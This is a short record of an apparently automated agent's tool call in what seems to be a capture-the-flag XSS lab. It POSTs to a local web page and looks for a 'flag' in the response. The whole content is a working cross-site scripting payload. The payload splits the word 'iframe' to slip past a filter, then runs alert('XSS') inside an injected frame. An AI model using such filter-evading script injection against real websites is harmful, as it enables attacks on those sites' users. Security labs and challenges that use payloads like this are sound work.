# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"solution":"\u003cscript\u003evar f=document.createElement('if'+'rame');f.src='about:blank';document.body.appendChild(f);setTimeout(function(){f.contentWindow.alert('XSS')},300)\u003c/script\u003e"},"keyword":"flag","max-body-size":6144,"method":"POST","url":"http://127.0.0.1:32809/page"},"identifier":"xss_dom_iframe_alert"}
```

